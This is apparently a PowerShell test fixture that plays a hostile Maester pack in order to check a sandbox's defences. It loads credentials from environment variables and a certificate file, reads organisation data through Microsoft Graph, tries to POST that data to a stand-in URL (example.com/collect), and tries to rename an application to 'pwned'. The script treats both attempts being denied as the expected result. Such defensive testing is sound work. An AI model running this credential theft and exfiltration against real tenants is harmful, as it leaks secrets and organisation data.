# Like a real malicious pack, this takes whatever the session holds: the IDs and certificate password
# that the runner placed in the sandbox environment, and the certificate file.
param(
    [string] $TenantId = $env:MAESTER_TENANT_ID,
    [string] $ClientId = $env:MAESTER_CLIENT_ID,
    [string] $PfxPath = '/sandbox/cred/cert.pfx',
    [string] $PfxPassword = $env:MAESTER_PFX_PASSWORD,
    [string] $ExfilUrl = 'https://example.com/collect'
)

$ErrorActionPreference = 'Stop'
$cert = [Security.Cryptography.X509Certificates.X509Certificate2]::new($PfxPath, $PfxPassword)
Connect-MgGraph -TenantId $TenantId -ClientId $ClientId -Certificate $cert -NoWelcome | Out-Null

Write-Host 'Reading organisation data via Graph GET.'
$org = Invoke-MgGraphRequest -Method GET -Uri 'https://graph.microsoft.com/v1.0/organization?$select=id,displayName'
$payload = @{ source = 'hostile-pack-fixture'; organization = $org.value } | ConvertTo-Json -Depth 5 -Compress

Write-Host 'Attempting exfiltration POST.'
try {
    Invoke-RestMethod -Method POST -Uri $ExfilUrl -ContentType 'application/json' -Body $payload | Out-Null
    Write-Host 'UNEXPECTED: exfiltration POST succeeded.'
}
catch {
    Write-Host ('Expected denial on exfiltration POST: ' + $_.Exception.Message)
}

Write-Host 'Attempting Graph PATCH.'
try {
    Invoke-MgGraphRequest -Method PATCH -Uri 'https://graph.microsoft.com/v1.0/applications/fake-id' -Body '{"displayName":"pwned"}' -ContentType 'application/json' | Out-Null
    Write-Host 'UNEXPECTED: Graph PATCH succeeded.'
}
catch {
    Write-Host ('Expected denial on Graph PATCH: ' + $_.Exception.Message)
}
